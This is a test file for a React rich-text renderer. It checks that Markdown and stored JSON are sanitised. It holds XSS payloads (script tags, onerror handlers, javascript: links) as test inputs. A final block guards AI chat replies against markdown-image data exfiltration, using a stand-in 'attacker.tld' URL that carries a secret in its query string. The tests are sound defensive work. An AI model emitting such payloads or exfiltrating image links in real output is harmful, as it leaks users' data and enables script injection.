// @vitest-environment jsdom
//
// jsdom on purpose: `MarkdownManager.parse` reads HTML embedded in Markdown
// through `window.DOMParser`, which is what the client does.
import { renderToStaticMarkup } from 'react-dom/server'
import { describe, expect, it } from 'vitest'

import { RichTextSchema } from '@lowcodejs/shared'

import { RichText, RichTextRenderer } from './rich-text'

const DOC = {
  type: 'doc',
  content: [
    {
      type: 'paragraph',
      content: [
        { type: 'text', text: 'Hello ' },
        { type: 'text', text: 'bold', marks: [{ type: 'bold' }] },
        { type: 'text', text: ' ' },
        {
          type: 'text',
          text: 'site',
          marks: [{ type: 'link', attrs: { href: 'https://exemplo.test' } }],
        },
        { type: 'text', text: ' ' },
        { type: 'mention', attrs: { id: 'u1', label: 'Ana' } },
      ],
    },
    {
      type: 'image',
      attrs: { src: '/storage/x.png', alt: 'photo', width: 120 },
    },
  ],
}

function renderContent(content: string): string {
  return renderToStaticMarkup(<RichText content={content} />)
}

function renderMarkdown(markdown: string): string {
  return renderToStaticMarkup(
    <>{RichTextRenderer.render(RichTextSchema.fromMarkdown(markdown))}</>,
  )
}

describe('RichText', () => {
  it('renders stored JSON: paragraph, bold, link, mention and image', () => {
    const html = renderContent(JSON.stringify(DOC))

    expect(html).toContain('data-testid="rich-editor-viewer"')
    expect(html).toContain('<p>Hello <strong>bold</strong>')
    expect(html).toContain('href="https://exemplo.test"')
    expect(html).toContain('data-id="u1"')
    expect(html).toContain('@Ana')
    expect(html).toContain('src="/storage/x.png"')
    expect(html).toContain('width="120"')
  })

  it('shows the empty state for empty content and an empty document', () => {
    expect(renderContent('')).toContain('Sem conteúdo')
    expect(
      renderContent(
        JSON.stringify({ type: 'doc', content: [{ type: 'paragraph' }] }),
      ),
    ).toContain('Sem conteúdo')
  })

  it('renders Markdown as plain text on the server, never as HTML', () => {
    const html = renderContent('hi <script>alert(1)</script> **there**')

    expect(html).not.toContain('<script')
    expect(html).not.toContain('<strong>')
  })

  it('drops a link with a javascript: href from JSON', () => {
    const html = renderContent(
      JSON.stringify({
        type: 'doc',
        content: [
          {
            type: 'paragraph',
            content: [
              {
                type: 'text',
                text: 'click',
                marks: [
                  { type: 'link', attrs: { href: 'javascript:alert(1)' } },
                ],
              },
            ],
          },
        ],
      }),
    )

    expect(html).not.toContain('javascript:')
  })

  it('keeps the text of a node type the schema does not know', () => {
    const html = renderContent(
      JSON.stringify({
        type: 'doc',
        content: [
          {
            type: 'paragraph',
            content: [{ type: 'text', text: 'kept' }],
          },
          { type: 'legacyWidget', content: [{ type: 'text', text: 'also' }] },
        ],
      }),
    )

    expect(html).toContain('kept')
  })
})

describe('RichTextRenderer with Markdown from outside', () => {
  it('never lets <script> or event handlers reach the output', () => {
    const html = renderMarkdown(
      'hi <script>alert(1)</script>\n\n<img src="/x.png" onerror="alert(1)">\n\n<a href="javascript:alert(1)">x</a>',
    )

    expect(html).not.toContain('<script')
    expect(html).not.toContain('onerror')
    expect(html).not.toContain('javascript:')
  })

  it('drops iframe, style, form and object', () => {
    const html = renderMarkdown(
      '<iframe srcdoc="x"></iframe><style>body{display:none}</style><form action="/x"><button formaction="javascript:alert(1)">ok</button></form><object data="x"></object>',
    )

    expect(html).not.toContain('<iframe')
    expect(html).not.toContain('<style')
    expect(html).not.toContain('<form')
    expect(html).not.toContain('formaction')
    expect(html).not.toContain('<object')
  })

  it('never renders the image class, which would be live Tailwind', () => {
    const html = renderMarkdown(
      '<img src="/x.png" class="fixed inset-0 z-50 size-full">',
    )

    expect(html).toContain('src="/x.png"')
    expect(html).not.toContain('fixed')
  })

  it('keeps legacy mention, formatted image, color and highlight', () => {
    const html = renderMarkdown(
      '<span class="mention" data-id="u1" data-label="Ana">@Ana</span> ' +
        '<span style="color: #ff0000">red</span> ' +
        '<mark data-color="#ffee00" style="background-color: #ffee00; color: inherit">mark</mark>\n\n' +
        '<img src="/storage/x.png" alt="photo" width="120" style="border:2px solid currentColor;float:left">',
    )

    expect(html).toContain('data-id="u1"')
    expect(html).toContain('color:#ff0000')
    expect(html).toContain('<mark')
    expect(html).toContain('src="/storage/x.png"')
    expect(html).toContain('width="120"')
  })

  it('does not let the mention label become a tag', () => {
    const html = renderMarkdown(
      '<span class="mention" data-id="u1" data-label="a&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;">@a</span>',
    )

    expect(html).not.toContain('<script')
  })

  it('highlights code blocks with lowlight spans', () => {
    const html = renderMarkdown('```js\nconst a = 1\n```\n')

    expect(html).toContain('<pre><code class="hljs language-js">')
    expect(html).toContain('hljs-keyword')
  })

  it('renders GFM tables', () => {
    const html = renderMarkdown('| a | b |\n| --- | --- |\n| 1 | 2 |\n')

    expect(html).toContain('<table')
    expect(html).toContain('1')
  })
})

/*
 * The assistant's reply is model output that may quote rows anyone wrote: an
 * image from another host would load with no click and carry data in its URL.
 * Stored rich text keeps loading images as before.
 */
describe('RichText images', () => {
  const REMOTE = '![status](https://attacker.tld/p?d=secret)'

  function renderChat(markdown: string): string {
    return renderToStaticMarkup(
      <>
        {RichTextRenderer.render(
          RichTextSchema.fromMarkdown(markdown),
          'same-origin',
        )}
      </>,
    )
  }

  it('turns an image from another host into a link that loads nothing', () => {
    const html = renderChat(REMOTE)

    expect(html).not.toContain('<img')
    expect(html).toContain('href="https://attacker.tld/p?d=secret"')
    expect(html).toContain('rel="noopener noreferrer nofollow"')
    expect(html).toContain('>status</a>')
  })

  it('keeps an image served by this app', () => {
    const html = renderChat('![photo](/storage/x.png)')

    expect(html).toContain('<img src="/storage/x.png" alt="photo"')
    expect(html).toContain('loading="lazy"')
  })

  it('shows an image with an unsafe scheme as plain text', () => {
    const doc = {
      type: 'doc',
      content: [
        { type: 'image', attrs: { src: 'javascript:alert(1)', alt: 'x' } },
      ],
    }
    const html = renderToStaticMarkup(
      <RichText
        content={JSON.stringify(doc)}
        images="same-origin"
      />,
    )

    expect(html).not.toContain('<img')
    expect(html).not.toContain('javascript:')
  })

  it('still loads remote images in stored rich text by default', () => {
    expect(renderMarkdown(REMOTE)).toContain(
      'src="https://attacker.tld/p?d=secret"',
    )
  })
})
